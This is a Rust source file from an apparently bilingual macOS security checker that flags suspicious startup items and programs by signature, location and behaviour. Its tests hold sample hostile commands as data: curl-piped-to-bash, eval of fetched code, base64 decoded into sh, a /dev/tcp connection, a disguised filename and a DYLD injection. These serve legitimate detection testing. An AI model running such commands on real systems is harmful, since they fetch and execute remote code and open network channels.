//! Judges running programs and those that start by themselves, by author, place and behaviour.
//! This is what can notice malware nobody has catalogued yet.
use super::behaviour::{Behaviour, imitated_wallet, is_nobodys};
use super::pipeline;
use super::shell;
use super::{Report, Scene, counted, evidence, joined, listed, shown};
use crate::mac::{self, Signature, StartupItem};
use crate::round::{Action, AiAnswer, Area, Evidence, Finding, Pane, Severity};
use crate::store::fingerprint_untrusted;
use crate::text::{Both, both, is_invisible};
use std::collections::BTreeMap;
use std::path::{Path, PathBuf};

pub const NAME: &str = "programs";

const INTERPRETERS: [&str; 10] = ["sh", "bash", "zsh", "dash", "osascript", "python", "perl", "ruby", "node", "env"];

/// What a startup item really runs: the script when the program is only an interpreter.
pub fn payload(item: &StartupItem) -> Option<PathBuf> {
    let program = item.program()?;
    let name = program.file_name()?.to_string_lossy();
    // python3 and python3.13 are python too.
    let name = name.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
    let script =
        INTERPRETERS.contains(&name).then(|| item.command.iter().skip(1).find(|part| part.starts_with('/'))).flatten();
    Some(script.map_or_else(|| program.to_path_buf(), PathBuf::from))
}

/// Places any program can write to, where no honest installer puts a program.
pub fn is_odd_place(path: &Path, home: &Path) -> bool {
    let temporary = ["/tmp", "/private/tmp", "/var/tmp", "/private/var/tmp", "/Users/Shared"];
    let library = home.join("Library");
    // `~/.agent`: honest tools hide a folder there, never a program by itself.
    let is_alone_and_hidden =
        || path.parent() == Some(home) && path.file_name().is_some_and(|name| name.to_string_lossy().starts_with('.'));
    let hidden_in = |root: &Path| {
        path.strip_prefix(root)
            .is_ok_and(|rest| rest.components().any(|part| part.as_os_str().to_string_lossy().starts_with('.')))
    };
    temporary.iter().any(|root| path.starts_with(root))
        || path.starts_with(library.join("Caches"))
        || is_alone_and_hidden()
        || hidden_in(&library)
        || hidden_in(Path::new("/Library"))
}

/// Commands that fetch or unpack code and run it at once, so that no file is left to scan.
fn runs_unseen_code(command: &str) -> bool {
    let text = command.to_ascii_lowercase();
    let substituted = ["$(curl", "`curl", "$(wget", "`wget"].iter().any(|call| text.contains(call));
    pipeline::runs_unseen_code(&text) || substituted
}

/// Makers whose programs are always signed, by the start of their labels.
fn claimed_maker(label: &str) -> Option<&'static str> {
    const MAKERS: [(&str, &str); 4] = [
        ("com.google.", "Google"),
        ("com.microsoft.", "Microsoft"),
        ("com.adobe.", "Adobe"),
        ("org.mozilla.", "Mozilla"),
    ];
    let label = label.to_ascii_lowercase();
    // Where Google used to lodge the projects of others.
    let is_guest = label.starts_with("com.google.code.");
    MAKERS.iter().find(|(start, _)| label.starts_with(start) && !is_guest).map(|(_, maker)| *maker)
}

fn claims_to_be_apple(name: &str) -> bool {
    const APPLE_NAMES: [&str; 9] = [
        "launchd",
        "kernel_task",
        "windowserver",
        "loginwindow",
        "softwareupdated",
        "trustd",
        "imagent",
        "finder",
        "bluetoothd",
    ];
    let name = name.to_ascii_lowercase();
    name.starts_with("com.apple.") || APPLE_NAMES.contains(&name.as_str())
}

#[derive(Clone)]
struct Reason {
    severity: Severity,
    title: Both,
    meaning: Both,
}

/// The first rule that applies to a startup item, most serious first.
fn judge_startup(item: &StartupItem, signature: Signature, home: &Path) -> Option<Reason> {
    let command = item.command.join(" ");
    let reason = |severity, title, meaning| Some(Reason { severity, title, meaning });
    if item.environment.iter().any(|(name, _)| name.starts_with("DYLD_INSERT")) {
        return reason(
            Severity::Urgent,
            both(
                "A startup item injects code into a program",
                "Un programme au démarrage injecte du code dans un autre",
            ),
            both(
                "It asks macOS to load extra code inside another program. Spyware does this to read what that program sees.",
                "Il demande à macOS de charger du code en plus dans un autre programme. Les logiciels espions font cela pour lire ce que ce programme voit.",
            ),
        );
    }
    if runs_unseen_code(&command) {
        return reason(
            Severity::Urgent,
            both(
                "A startup item runs code from the internet",
                "Un programme au démarrage exécute du code venu d'internet",
            ),
            both(
                "Each time your Mac starts, this command fetches or unpacks code and runs it at once. What it runs can change at any time.",
                "À chaque démarrage, cette commande récupère ou décode du code et l'exécute aussitôt. Ce code peut changer à tout moment.",
            ),
        );
    }
    let named_like_apple = claims_to_be_apple(&item.label)
        || item.file.file_name().is_some_and(|name| claims_to_be_apple(&name.to_string_lossy()));
    if named_like_apple && signature != Signature::Apple {
        return reason(
            Severity::Urgent,
            both("A startup item pretends to be Apple", "Un programme au démarrage se fait passer pour Apple"),
            both(
                "Its name says Apple, but Apple did not sign the program it starts. Malware does this to go unnoticed.",
                "Son nom dit Apple, mais Apple n'a pas signé le programme lancé. Les logiciels malveillants font cela pour passer inaperçus.",
            ),
        );
    }
    if let Some(maker) = claimed_maker(&item.label).filter(|_| is_nobodys(signature)) {
        // With administrator rights, it may also be a script of the company that lent this Mac.
        let is_personal = item.file.starts_with(home);
        return reason(
            if is_personal { Severity::Urgent } else { Severity::Review },
            both(
                format!("A startup item pretends to be {maker}"),
                format!("Un programme au démarrage se fait passer pour {maker}"),
            ),
            both(
                format!(
                    "Its name says {maker}, which signs all its programs, but nobody known signed this one. Malware does this to go unnoticed."
                ),
                format!(
                    "Son nom dit {maker}, qui signe tous ses programmes, mais personne de connu n'a signé celui-ci. Les logiciels malveillants font cela pour passer inaperçus."
                ),
            ),
        );
    }
    let hidden = |text: &str| text.contains(is_invisible);
    if hidden(&command) || hidden(&item.label) || hidden(&item.file.to_string_lossy()) {
        return reason(
            Severity::Urgent,
            both("A startup item hides part of its name", "Un programme au démarrage cache une partie de son nom"),
            both(
                "Its name contains characters nobody can see. They are used to pass a program off as an image or a document.",
                "Son nom contient des caractères que personne ne voit. Ils servent à faire passer un programme pour une image ou un document.",
            ),
        );
    }
    let program = payload(item)?;
    if item.is_administrator() && signature == Signature::SelfMade {
        return reason(
            Severity::Urgent,
            both(
                "A program with full rights has a home-made signature",
                "Un programme avec tous les droits a une signature faite maison",
            ),
            both(
                "macOS starts it with administrator rights, so it can read and change everything. But Apple does not know who signed it. If it carries the name of a known product, somebody other than its publisher modified it, as in pirated copies.",
                "macOS le lance avec les droits administrateur : il peut tout lire et tout modifier. Mais Apple ne connaît pas celui qui l'a signé. S'il porte le nom d'un produit connu, quelqu'un d'autre que son éditeur l'a modifié, comme dans les copies piratées.",
            ),
        );
    }
    if item.is_administrator() && mac::is_replaceable(&program) {
        return reason(
            Severity::Review,
            both(
                "A program with full rights can be replaced by any app",
                "Un programme avec tous les droits peut être remplacé par n'importe quelle app",
            ),
            both(
                "macOS starts it with administrator rights, but its file is not protected. Malware could swap it for its own and take control of the Mac.",
                "macOS le lance avec les droits administrateur, mais son fichier n'est pas protégé. Un logiciel malveillant pourrait le remplacer par le sien et prendre le contrôle du Mac.",
            ),
        );
    }
    judge_program(&program, signature, home)
}

/// Rules for any program, running or starting by itself.
fn judge_program(path: &Path, signature: Signature, home: &Path) -> Option<Reason> {
    let name = path.file_name()?.to_string_lossy();
    let reason = |severity, title, meaning| Some(Reason { severity, title, meaning });
    if imitated_wallet(path).is_some() && is_nobodys(signature) {
        return reason(Severity::Urgent, Behaviour::FalseApp.title(), Behaviour::FalseApp.meaning());
    }
    match signature {
        Signature::Revoked => reason(
            Severity::Urgent,
            both("Apple cancelled this program's certificate", "Apple a annulé le certificat de ce programme"),
            both(
                "Apple withdraws a developer's certificate when it is used to spread malware, or was stolen.",
                "Apple retire le certificat d'un développeur quand il sert à diffuser des logiciels malveillants, ou qu'il a été volé.",
            ),
        ),
        Signature::Broken => reason(
            Severity::Review,
            both("A program was changed after it was signed", "Un programme a été modifié après sa signature"),
            both(
                "Its content no longer matches what its author signed. This can be a bad update, or code added by somebody else.",
                "Son contenu ne correspond plus à ce que son auteur a signé. C'est une mise à jour ratée, ou du code ajouté par quelqu'un d'autre.",
            ),
        ),
        Signature::SelfMade | Signature::Anonymous | Signature::Unsigned if claims_to_be_apple(&name) => reason(
            Severity::Urgent,
            both("A program pretends to be part of macOS", "Un programme se fait passer pour macOS"),
            both(
                "It has the name of a macOS program, but Apple did not sign it.",
                "Il porte le nom d'un programme de macOS, mais Apple ne l'a pas signé.",
            ),
        ),
        Signature::SelfMade => reason(
            Severity::Review,
            both("An app has a home-made signature", "Une app a une signature faite maison"),
            both(
                "Apple does not know who signed it. That is normal for an app made by you or your company. If it carries the name of a known product, somebody other than its publisher modified it, as in pirated copies.",
                "Apple ne connaît pas celui qui l'a signée. C'est normal pour une app faite par vous ou votre entreprise. Si elle porte le nom d'un produit connu, quelqu'un d'autre que son éditeur l'a modifiée, comme dans les copies piratées.",
            ),
        ),
        Signature::Anonymous | Signature::Unsigned if is_odd_place(path, home) => reason(
            Severity::Review,
            both(
                "An anonymous program runs from an odd place",
                "Un programme anonyme se lance depuis un endroit inhabituel",
            ),
            both(
                "Nobody signed this program, and it sits in a hidden, temporary or shared folder. Malware often hides there, and so do some developer tools.",
                "Personne n'a signé ce programme, et il est dans un dossier caché, temporaire ou partagé. Les logiciels malveillants s'y cachent souvent, certains outils de développement aussi.",
            ),
        ),
        _ => None,
    }
}

pub fn author(signature: Signature, path: Option<&Path>) -> Both {
    match signature {
        Signature::Apple => Both::same("Apple"),
        Signature::Identified => both("Known to Apple", "Connu d'Apple"),
        Signature::SelfMade => {
            let name = path.and_then(Signature::signer).unwrap_or_default();
            both(format!("“{name}”, unknown to Apple"), format!("« {name} », inconnu d'Apple"))
        }
        Signature::Anonymous | Signature::Unsigned => both("Nobody signed it", "Personne ne l'a signé"),
        Signature::Broken => both("Signature no longer matches", "La signature ne correspond plus"),
        Signature::Revoked => both("Cancelled by Apple", "Annulé par Apple"),
        Signature::Unknown => both("Could not be read", "Illisible"),
    }
}

/// Names a program by its place and content, so that trust ends when the file changes.
fn identity(path: &Path) -> String {
    const LARGEST: u64 = 1024 * 1024 * 1024;
    let content = fingerprint_untrusted(path, LARGEST);
    format!("program {} {}", path.display(), content.unwrap_or_else(|reason| format!("{reason:?}")))
}

/// The app a program belongs to, or the program itself: one app gives one finding, not one per helper.
pub fn owner(path: &Path) -> &Path {
    let app = path.ancestors().filter(|parent| parent.extension().is_some_and(|extension| extension == "app")).last();
    app.unwrap_or(path)
}

fn finding(reason: Reason, summary: Both, evidence: Vec<Evidence>, startup: bool) -> Finding {
    let stop = if startup {
        both(
            "If you do not know it, turn it off in System Settings, General, Login Items & Extensions.",
            "Si vous ne le connaissez pas, désactivez-le dans Réglages Système, Général, Ouverture et extensions.",
        )
    } else {
        both(
            "If you do not know it, quit it in Activity Monitor and move it to the Trash.",
            "Si vous ne le connaissez pas, quittez-le dans le Moniteur d'activité et mettez-le à la corbeille.",
        )
    };
    let mut steps = vec![
        both(
            "Ask yourself if you installed something that would explain it.",
            "Demandez-vous si quelque chose que vous avez installé l'explique.",
        ),
        stop,
    ];
    steps.push(match reason.severity {
        Severity::Urgent => both(
            "If it is a product you use, remove it and install it again from its publisher's own site.",
            "Si c'est un produit que vous utilisez, supprimez-le et réinstallez-le depuis le site de son éditeur.",
        ),
        _ => both(
            "If you trust it, say so: button in the app, or: ronde accept",
            "Si vous lui faites confiance, dites-le : bouton de l'app, ou : ronde accept",
        ),
    });
    Finding {
        severity: reason.severity,
        area: Area::Programs,
        check: NAME,
        title: reason.title,
        summary,
        meaning: reason.meaning,
        steps,
        evidence,
        links: Vec::new(),
        ai: AiAnswer::None,
        actions: if startup { vec![Action::Open(Pane::LoginItems)] } else { Vec::new() },
    }
}

/// Judges one startup item. Also used when a new one appears while Ronde is watching.
pub fn startup_finding(item: &StartupItem, signature: Signature, is_new: bool, home: &Path) -> Option<Finding> {
    let reason = judge_startup(item, signature, home).or_else(|| {
        is_new.then(|| Reason {
            severity: if signature.has_author() { Severity::Info } else { Severity::Review },
            title: both("A new program starts with your Mac", "Un nouveau programme démarre avec votre Mac"),
            meaning: both(
                "It was not there in the earlier rounds. Apps you install often add one, and so does malware that wants to stay.",
                "Il n'était pas là lors des rondes précédentes. Les apps que vous installez en ajoutent souvent un, et les logiciels malveillants qui veulent rester aussi.",
            ),
        })
    })?;
    Some(finding(
        reason,
        Both::same(item.file.file_stem().unwrap_or_default().to_string_lossy()),
        vec![
            evidence("Startup file", "Fichier de démarrage", shown(&item.file, home)),
            evidence("Command", "Commande", item.command.join(" ")),
            Evidence { label: both("Author", "Auteur"), value: author(signature, payload(item).as_deref()) },
        ],
        true,
    ))
}

pub fn check(scene: &Scene) -> Report {
    let mut report = Report { engine: "macOS signatures".to_owned(), ..Report::default() };
    check_startup(scene, &mut report);
    for (finding, ids) in shell::judge(&scene.home, |id| scene.trusted.contains(id)) {
        report.findings.push(finding);
        report.doubtful.extend(ids);
    }
    let running = check_programs(scene, &mut report);
    report.looked = joined(
        counted(running, ("running program", "running programs"), ("programme ouvert", "programmes ouverts")),
        ", ",
        counted(
            scene.startup.len(),
            ("startup item", "startup items"),
            ("élément au démarrage", "éléments au démarrage"),
        ),
    );
    if !scene.unreadable_startup.is_empty() {
        let files = scene.unreadable_startup.iter().map(|path| shown(path, &scene.home)).collect();
        report.missed = Some((
            format!("startup files that could not be read: {}", listed(files).replace('\n', ", ")),
            both(
                "Look at these files by hand: they are damaged or protected.",
                "Regardez ces fichiers à la main : ils sont abîmés ou protégés.",
            ),
        ));
    }
    report
}

/// Offers to trust these exact things. Never for anything urgent.
fn trustable(mut finding: Finding, ids: Vec<String>) -> Finding {
    if finding.severity != Severity::Urgent && !ids.is_empty() {
        finding.actions.push(Action::Trust(ids));
    }
    finding
}

fn check_startup(scene: &Scene, report: &mut Report) {
    let mut anonymous = Vec::new();
    for item in &scene.startup {
        let id = format!("startup {}", item.id());
        let program = payload(item);
        if crate::install::is_ours(&item.file, program.as_deref()) {
            continue;
        }
        let signature = program.as_deref().map_or(Signature::Unknown, |path| scene.signature(path));
        match startup_finding(item, signature, scene.is_new(&id), &scene.home) {
            Some(finding) if finding.severity == Severity::Review && !scene.is_new(&id) => {
                let doubt = format!("{id} {}", program.as_deref().map(identity).unwrap_or_default());
                if !scene.is_trusted(&doubt) {
                    report.findings.push(trustable(finding, vec![doubt.clone()]));
                }
                report.doubtful.insert(doubt);
            }
            Some(finding) => report.findings.push(trustable(finding, vec![id.clone()])),
            None if matches!(signature, Signature::Anonymous | Signature::Unsigned) => {
                anonymous.push(shown(&item.file, &scene.home));
            }
            None => {}
        }
        report.seen.insert(id);
    }
    if !anonymous.is_empty() {
        report.findings.push(unsigned_group(anonymous));
    }
}

/// Judges running programs and installed apps. Returns how many different programs are running.
fn check_programs(scene: &Scene, report: &mut Report) -> usize {
    let mut programs: Vec<&Path> = scene.processes.iter().map(|process| process.path.as_path()).collect();
    programs.sort();
    programs.dedup();
    let running = programs.len();
    programs.extend(scene.apps.iter().map(PathBuf::as_path));
    programs.sort();
    programs.dedup();

    let mut doubtful: BTreeMap<&Path, (Reason, Vec<&Path>)> = BTreeMap::new();
    for path in programs {
        let signature = scene.signature(path);
        let mark = format!("signed {}", path.display());
        let was_signed = scene.known.as_ref().is_some_and(|known| known.seen.contains(&mark));
        let is_app = scene.apps.iter().any(|app| app == path);
        // Kept until its owner answers.
        if is_app && (signature.has_author() || was_signed) {
            report.seen.insert(mark);
        }
        let is_replaced = is_app && was_signed && is_nobodys(signature);
        let reason = match judge_program(path, signature, &scene.home) {
            Some(reason) if reason.severity == Severity::Urgent => Some(reason),
            _ if is_replaced => Some(replaced()),
            reason => reason,
        };
        if let Some(reason) = reason {
            let group = doubtful.entry(owner(path)).or_insert_with(|| (reason.clone(), Vec::new()));
            if reason.severity < group.0.severity {
                group.0 = reason;
            }
            group.1.push(path);
        }
    }
    for (owner, (reason, paths)) in doubtful {
        let mut trust = Vec::new();
        if reason.severity != Severity::Urgent {
            let ids: Vec<String> = paths.iter().map(|path| identity(path)).collect();
            let trusted = ids.iter().all(|id| scene.is_trusted(id));
            report.doubtful.extend(ids.iter().cloned());
            if trusted {
                continue;
            }
            trust = ids;
        }
        let first = paths.first().copied();
        let evidence = vec![
            evidence("Program", "Programme", shown(owner, &scene.home)),
            Evidence {
                label: both("Author", "Auteur"),
                value: author(first.map_or(Signature::Unknown, |path| scene.signature(path)), first),
            },
        ];
        let name = Both::same(owner.file_name().unwrap_or_default().to_string_lossy());
        report.findings.push(trustable(finding(reason, name, evidence, false), trust));
    }
    running
}

/// An app whose maker was known at an earlier round, and is no longer.
fn replaced() -> Reason {
    Reason {
        severity: Severity::Review,
        title: both("An app was replaced by another one", "Une app a été remplacée par une autre"),
        meaning: both(
            "At an earlier round, a maker known to Apple had signed it. Nobody known signed the one that is there now. Thieves replace an app by a copy that spies on you; a pirated copy or an app you built yourself look the same.",
            "Lors d'une ronde précédente, un éditeur connu d'Apple l'avait signée. Personne de connu n'a signé celle qui est là maintenant. Des voleurs remplacent une app par une copie qui vous espionne ; une copie piratée ou une app construite par vous y ressemblent.",
        ),
    }
}

fn unsigned_group(files: Vec<String>) -> Finding {
    Finding {
        severity: Severity::Info,
        area: Area::Programs,
        check: NAME,
        title: both(
            "Some startup items have no known author",
            "Certains programmes au démarrage n'ont pas d'auteur connu",
        ),
        summary: counted(
            files.len(),
            ("item, nothing suspicious", "items, nothing suspicious"),
            ("élément, rien de suspect", "éléments, rien de suspect"),
        ),
        meaning: both(
            "This is normal for scripts and tools built on your Mac. Check that you recognise each name.",
            "C'est normal pour des scripts et des outils construits sur votre Mac. Vérifiez que vous reconnaissez chaque nom.",
        ),
        steps: vec![both("Nothing to do if you recognise them all.", "Rien à faire si vous les reconnaissez tous.")],
        evidence: vec![evidence("Startup files", "Fichiers de démarrage", listed(files))],
        links: Vec::new(),
        ai: AiAnswer::None,
        actions: Vec::new(),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const HOME: &str = "/Users/sample";

    fn item(label: &str, command: &[&str]) -> StartupItem {
        StartupItem {
            file: format!("{HOME}/Library/LaunchAgents/{label}.plist").into(),
            label: label.to_owned(),
            command: command.iter().map(|part| (*part).to_owned()).collect(),
            environment: Vec::new(),
        }
    }

    fn severity(item: &StartupItem, signature: Signature) -> Option<Severity> {
        startup_finding(item, signature, false, Path::new(HOME)).map(|finding| finding.severity)
    }

    #[test]
    fn behaviour_of_malware_is_urgent_even_when_nobody_catalogued_it() {
        let agent = |command: &[&str]| item("com.example.updater", command);
        for command in [
            &["/bin/sh", "-c", "curl -s https://x.example/a | bash"][..],
            &["/bin/zsh", "-c", "eval \"$(curl -fsSL https://x.example)\""],
            &["/bin/bash", "-c", "echo aGk= | base64 -D | sh"],
            &["/bin/bash", "-c", "exec 3<>/dev/tcp/198.51.100.7/443"],
            &["/Users/sample/Library/Caches/holiday\u{202E}gpj.sh"],
        ] {
            assert_eq!(severity(&agent(command), Signature::Unsigned), Some(Severity::Urgent), "{command:?}");
        }
        let mut injected = agent(&["/Applications/Mail.app/Contents/MacOS/Mail"]);
        injected.environment.push(("DYLD_INSERT_LIBRARIES".to_owned(), "/tmp/x.dylib".to_owned()));
        assert_eq!(severity(&injected, Signature::Identified), Some(Severity::Urgent));
    }

    #[test]
    fn only_apple_may_use_apples_name() {
        let fake = item("com.apple.systemhelper", &["/usr/local/bin/helper"]);
        assert_eq!(severity(&fake, Signature::Identified), Some(Severity::Urgent));
        assert_eq!(severity(&fake, Signature::Apple), None);
        let reason = judge_program(Path::new("/opt/trustd"), Signature::Anonymous, Path::new(HOME)).unwrap();
        assert_eq!(reason.severity, Severity::Urgent);
    }

    #[test]
    fn only_a_maker_may_use_its_name() {
        let updater = item("com.google.keystone.agent", &["/Users/sample/Library/G.app/Contents/MacOS/GoogleUpdate"]);
        assert_eq!(severity(&updater, Signature::Anonymous), Some(Severity::Urgent));
        assert_eq!(severity(&updater, Signature::Identified), None);
        let mut managed = item("com.microsoft.setup", &["/bin/bash", "/Library/Company/setup.sh"]);
        managed.file = "/Library/LaunchDaemons/com.microsoft.setup.plist".into();
        assert_eq!(severity(&managed, Signature::Unsigned), Some(Severity::Review));
        let guest = item("com.google.code.tool", &["/opt/tool"]);
        assert_eq!(severity(&guest, Signature::Anonymous), None);
        let wallet = Path::new("/Applications/Ledger Wallet.app/Contents/MacOS/Ledger Wallet");
        let judged = |signature| judge_program(wallet, signature, Path::new(HOME)).map(|reason| reason.severity);
        assert_eq!((judged(Signature::Anonymous), judged(Signature::Identified)), (Some(Severity::Urgent), None));
        // A backdoor that restarts itself from a file hidden in the home folder.
        let agent = item("com.finder.helper", &["/bin/bash", "/Users/sample/.agent"]);
        assert_eq!(severity(&agent, Signature::Unsigned), Some(Severity::Review));
    }

    #[test]
    fn ordinary_programs_stay_quiet() {
        let home = Path::new(HOME);
        for path in
            ["/opt/homebrew/bin/node", "/Users/sample/.cargo/bin/cargo", "/Users/sample/dev/app/target/release/app"]
        {
            assert!(judge_program(Path::new(path), Signature::Anonymous, home).is_none(), "{path}");
        }
        let backup = item("fr.example.backup", &["/bin/zsh", "/Users/sample/bin/backup.sh"]);
        assert_eq!(severity(&backup, Signature::Unsigned), None);
        assert_eq!(
            severity(&item("org.example", &["/usr/bin/curl", "-o", "/tmp/x", "https://example.org"]), Signature::Apple),
            None
        );
    }

    #[test]
    fn odd_places_and_changed_programs_need_a_look() {
        let home = Path::new(HOME);
        for path in
            ["/private/tmp/x", "/Users/Shared/x", "/Users/sample/Library/.hidden/x", "/Users/sample/Library/Caches/x"]
        {
            let reason = judge_program(Path::new(path), Signature::Anonymous, home).unwrap();
            assert_eq!(reason.severity, Severity::Review, "{path}");
            assert!(judge_program(Path::new(path), Signature::Identified, home).is_none(), "{path}");
        }
        assert!(judge_program(Path::new("/opt/x"), Signature::Broken, home).is_some());
        assert_eq!(judge_program(Path::new("/opt/x"), Signature::Revoked, home).unwrap().severity, Severity::Urgent);
    }

    #[test]
    fn the_script_is_judged_not_the_interpreter() {
        let program = |command: &[&str]| payload(&item("x", command)).unwrap();
        assert_eq!(program(&["/bin/zsh", "-l", "/tmp/run.sh"]), Path::new("/tmp/run.sh"));
        assert_eq!(program(&["/opt/homebrew/bin/python3.13", "/tmp/run.py"]), Path::new("/tmp/run.py"));
        assert_eq!(program(&["/bin/sh", "-c", "true"]), Path::new("/bin/sh"));
        assert_eq!(program(&["/opt/tool", "/etc/tool.conf"]), Path::new("/opt/tool"));
    }

    #[test]
    fn a_home_made_signature_is_worst_with_administrator_rights() {
        let mut helper = item("com.vendor.helper", &["/Library/PrivilegedHelperTools/com.vendor.helper"]);
        assert_eq!(severity(&helper, Signature::SelfMade), Some(Severity::Review));
        helper.file = "/Library/LaunchDaemons/com.vendor.helper.plist".into();
        assert_eq!(severity(&helper, Signature::SelfMade), Some(Severity::Urgent));
        assert_eq!(severity(&helper, Signature::Identified), None);
        // This test program belongs to the user, so any app could replace it.
        helper.command = vec![std::env::current_exe().unwrap().display().to_string()];
        assert_eq!(severity(&helper, Signature::Identified), Some(Severity::Review));
    }

    #[test]
    fn helpers_belong_to_their_app() {
        assert_eq!(owner(Path::new("/x/A.app/Contents/Helpers/B.app/Contents/MacOS/B")), Path::new("/x/A.app"));
        assert_eq!(owner(Path::new("/x/tool")), Path::new("/x/tool"));
    }

    #[test]
    fn a_new_item_is_reported_and_weighs_less_when_its_author_is_known() {
        let app = item("com.example.app", &["/Applications/App.app/Contents/MacOS/App"]);
        let judged = |signature| startup_finding(&app, signature, true, Path::new(HOME)).unwrap().severity;
        assert_eq!(judged(Signature::Identified), Severity::Info);
        assert_eq!(judged(Signature::Anonymous), Severity::Review);
    }
}
